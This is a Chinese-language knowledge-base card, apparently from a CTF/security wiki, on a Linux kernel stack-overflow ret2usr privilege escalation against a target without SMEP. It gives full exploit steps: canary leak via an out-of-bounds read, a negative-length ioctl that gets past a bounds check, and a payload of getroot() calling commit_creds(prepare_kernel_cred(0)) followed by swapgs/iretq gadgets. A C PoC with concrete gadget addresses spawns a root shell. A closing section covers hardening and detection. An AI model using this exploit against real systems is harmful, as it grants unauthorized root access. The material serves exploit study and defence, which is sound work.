---
id: binary-pwn-kernel-stack-overflow-ret2usr-no-smep
title: 无 SMEP 的内核栈溢出 ret2usr：返回地址覆盖为用户态 getroot() 函数，ring0 执行用户代码调 commit_creds(prepare_kernel_cred(0)) 后 swapgs+iretq 返回用户态
type: scenario
domain: binary
path: binary/pwn/kernel
technique: kernel-stack-overflow-ret2usr-no-smep
tags:
- kernel
- pwn
- linux
- stack-overflow
- ret2usr
- smep
- commit-creds
- swapgs
- iretq
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1342
  verified_at: '2026-12-17T02:40:18+08:00'
  notes: 已对照原文 Ret2usr 小节、EXP 与 3 张调试截图核对：getroot 函数指针调 prepare_kernel_cred(0)/commit_creds、swapgs;popfq;ret 0xffffffff81a012da、iretq 0xffffffff81050ac2、canary 偏移 0x40/返回地址 0x50、0xffffffff000000f0 长度绕过 a1>63 均与原文一致；与 SMEP 开启的 kernel ROP 卡为不同环境下的变体，dedup_review 成立；未在本机复跑
url: /docs/binary/pwn/kernel/binary-pwn-kernel-stack-overflow-ret2usr-no-smep/
draft: false
kb_aliases:
- 内核 ret2usr
- ret2usr 提权
- ring0 执行用户态代码
- 内核栈溢出 ret2usr
- swapgs popfq iretq
- prepare_kernel_cred commit_creds 用户态函数
---

## 一句话结论

内核栈溢出已能控制返回地址、且目标未开启 SMEP（如 QEMU 默认 CPU 模型不带 `+smep`）时，可以不走 kernel ROP：把返回地址直接覆盖为**用户态函数** `getroot()` 的地址，CPU 在 ring0 取指用户页执行该函数，函数内用函数指针调用 `prepare_kernel_cred(0)` 与 `commit_creds` 完成提权，再用 `swapgs; popfq; ret` + `iretq` 加保存的 iret 帧返回用户态 `getshell()` 执行 `system("/bin/sh")`。

## 原理

- **为什么能执行用户代码**：x86_64 上没有 SMEP 时，ring0 取指不区分页面的 U/S 位——内核空间可以访问用户空间，于是能"以 ring0 特权执行用户空间的代码"。SMEP（CR4 第 20 位）正是为禁止 ring0 执行用户页而设；QEMU 默认 `qemu64` CPU 模型不带 SMEP，未显式 `+smep` 时即可 ret2usr。SMAP（bit21）只限制 ring0 访问用户数据，不影响本链对用户代码的取指。
- **getroot()**：把内核符号地址存进函数指针再调用——`char *(*pkc)(int) = prepare_kernel_cred; void (*cc)(char *) = commit_creds; (*cc)((*pkc)(0));`。此时 CPU 处于 ring0，直接调用内核函数合法，当前进程 cred 被替换为 root。
- **返回用户态**：提权后仍在内核态，需 `swapgs; popfq; ret`（恢复用户 GS，并用栈上 0 占位）后接 `iretq`，由 iret 帧 `[getshell, user_cs, user_rflags, user_rsp, user_ss]` 弹回用户态。这些寄存器在进入内核前用 `save_state()`（`mov user_cs, cs; mov user_ss, ss; mov user_rsp, rsp; pushf; pop user_flag`）保存。
- **与 kernel ROP 的关系**：溢出与 canary 泄露完全相同（同模块读接口泄露 canary；栈布局为拷贝缓冲偏移 0x40 处 canary、0x50 处返回地址）；唯一差别是把返回地址处的 `commit_creds(prepare_kernel_cred(0))` ROP 片段整体换成一个用户态函数地址 `getroot`，payload 更短。若 SMEP 开启，ret2usr 会在取指用户页时崩溃，需改用纯 kernel ROP 或先写 CR4 关闭 SMEP。
- **KASLR**：`prepare_kernel_cred`/`commit_creds` 的运行时地址可从可读的 `/proc/kallsyms`（或落盘副本）取得；gadget 地址按 `运行时地址 − vmlinux 静态地址` 求偏移后统一换算。

## 触发条件

- 内核模块存在栈溢出且可控制返回地址（示例：`core_copy_func` 把 64 位参数截成 16 位长度用于 `qmemcpy` 到 0x50 栈缓冲区，用高位为负、低 16 位较大的 64 位参数绕过 `a1 > 63` 检查）。
- 能绕过栈 canary（示例：同模块 `core_read` 的可控 `off` 越界读出 canary）。
- SMEP 未开启（QEMU 默认 CPU 或 `-cpu ... nosmep`）；KPTI 未开启（否则裸 `swapgs; iretq` 返回失败，需 KPTI trampoline）。
- 已知 `prepare_kernel_cred`/`commit_creds` 地址（kallsyms/vmlinux），并能保存用户态 cs/ss/rsp/rflags。
- 用户态存在可执行的 `getroot()`/`getshell()` 函数（用户页可执行，无 NX 影响）。

## 利用步骤

1. 逆向模块，确认溢出函数与栈布局（canary 位于拷贝缓冲偏移 0x40、返回地址偏移 0x50，按实际反汇编校准）。
2. 通过同模块读接口（先设置 `off=0x40`，再触发读 64 字节）泄露栈 canary。
3. 从 kallsyms 或 vmlinux 得到 `prepare_kernel_cred`、`commit_creds` 的运行时地址（KASLR 偏移 = 运行时地址 − vmlinux 静态地址，统一加到 gadget 地址上）。
4. `save_state()` 保存 `user_cs/user_ss/user_rsp/user_flag`；准备 `getroot()`（函数指针调 `commit_creds(prepare_kernel_cred(0))`）与 `getshell()`（`system("/bin/sh")`）。
5. 构造溢出载荷：8 个 qword 填充（0x40）→ canary → 1 个 qword 填充（0x48）→ `&getroot`（返回地址 0x50）→ `swapgs; popfq; ret` → 0 → `iretq` → `getshell` → `user_cs` → `user_flag` → `user_rsp` → `user_ss`。
6. 用写接口把载荷送入模块缓冲区，再触发溢出 ioctl（长度参数取高位为负、低 16 位等于载荷字节数的 64 位值，如 `0xffffffff000000f0`）；不要把长度直接传成 32 位 `-1`，否则被零扩展成正数而被 `a1 > 63` 检查拒绝。
7. 返回用户态后 `getshell()` 执行 `system("/bin/sh")` 得到 root shell。

## PoC

```c
void save_state() {
    __asm__("mov user_cs, cs; mov user_ss, ss; mov user_rsp, rsp; pushf; pop user_flag;");
}
void getroot() {
    char *(*pkc)(int) = prepare_kernel_cred;
    void (*cc)(char *) = commit_creds;
    (*cc)((*pkc)(0));
}
void getshell() { system("/bin/sh"); }

unsigned long rop[20] = {
    0x9090909090909090, 0x9090909090909090, 0x9090909090909090, 0x9090909090909090,
    0x9090909090909090, 0x9090909090909090, 0x9090909090909090, 0x9090909090909090,
    canary_,
    0x9090909090909090,
    (unsigned long)getroot,                    // 与 kernel ROP 版本的唯一关键差别
    0xffffffff81a012da + offset_size,          // swapgs; popfq; ret
    0,
    0xffffffff81050ac2 + offset_size,          // iretq
    (unsigned long)getshell,
    user_cs, user_flag, user_rsp, user_ss
};
write(fd, rop, 0xf0);
ioctl(fd, 1719109786, 0xffffffff000000f0);     // 低 16 位 0xf0 为拷贝长度，高位为负绕过 >63 检查
```

说明：`offset_size = 运行时 prepare_kernel_cred 地址 − vmlinux 中静态地址`；`getroot` 在 ring0 以用户态函数指针完成提权。原文未给出该变体独立运行截图，PoC 未在本机复跑。

## 变体与关联

- **SMEP 开启**：不能 ret2usr 到用户函数，改用纯 kernel ROP 调 `commit_creds(prepare_kernel_cred(0))`（[[binary-pwn-kernel-smep-bypass-kernel-rop-commit-creds]]），或 ROP 先写 CR4 清 SMEP/SMAP 再 ret2usr（[[binary-pwn-kernel-stack-leak-cr4-smep-smap-ret2usr]]）。
- **KPTI 开启**：链尾 `swapgs; iretq` 需换成 `swapgs_restore_regs_and_return_to_usermode` trampoline（[[binary-pwn-kernel-kpti-bypass-swapgs-restore-trampoline]]）。
- **载体变体**：同一溢出（core 模块 16 位截断 + core_read canary 泄露）的 ROP 版本见 [[binary-pwn-kernel-core-stack-overflow-rop]]；无 canary 的入门栈溢出 ret2usr 见 [[binary-pwn-kernel-linux-qemu-gdb-null-deref-stack-overflow-ret2usr-demo]]；mmap 低地址 shellcode ret2usr 见 [[binary-pwn-kernel-module-mmap-low-address-shellcode-ret2usr]]；ARM32 PXN 关闭下的栈溢出 ret2usr 见 [[binary-pwn-kernel-android-arm32-proc-write-stack-overflow-ret2usr]]。
- **边界**：SMEP 开启（或 QEMU 显式 `+smep`）时本链触发 `unable to execute userspace code (SMEP?)` 崩溃；KPTI 开启时裸 iretq 失败；无 canary 泄露时过不了栈保护；新内核 CR4 pinning 使写 CR4 路线失效时只能用纯内核 ROP。

## 检测与防御

- **加固**：开启并锁定 SMEP/SMAP、KPTI、KASLR 与 stack canary；QEMU 靶机显式 `+smep,+smap`。
- **检测**：内核日志出现 `unable to execute userspace code (SMEP?)`、oops 中 RIP 落在用户地址段；驱动栈溢出崩溃/stack smashing。
- **修复**：驱动长度参数统一用 `size_t` 并在拷贝前做边界校验；限制非特权用户访问自定义模块设备节点与 `/proc/kallsyms`、dmesg。
